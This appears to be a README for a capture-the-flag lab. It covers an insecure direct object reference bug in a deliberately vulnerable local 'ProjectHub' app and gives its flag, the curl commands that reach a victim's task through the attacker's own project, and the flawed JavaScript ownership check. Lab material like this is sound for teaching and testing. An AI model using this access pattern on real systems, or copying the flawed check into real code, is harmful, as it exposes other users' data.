# Nested Resource IDOR — Easy

**Category:** 05-idor
**Flag:** `FLAG{nested_resource_idor_easy_ok}`

## Objective

ProjectHub nests tasks under projects. The project-ownership check is
correct. The task itself? Nobody checks which project it actually
belongs to.

## Run

```bash
./run.sh   # port 13201
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13201/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13201/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYPID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['projectId'])")

curl -s "http://localhost:13201/api/projects/$MYPID/tasks/1" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (!project || project.ownerId !== req.userId) return res.status(403)...;  // ✅ checks the project
const task = tasks.find((t) => t.id === Number(req.params.taskId));          // 🚨 ignores t.projectId entirely
```

Task `1` belongs to project `1` (the victim's), but asking for it
through YOUR OWN (legitimately-owned) project id still returns it —
the code never confirms the task is actually a child of the project
in the URL.
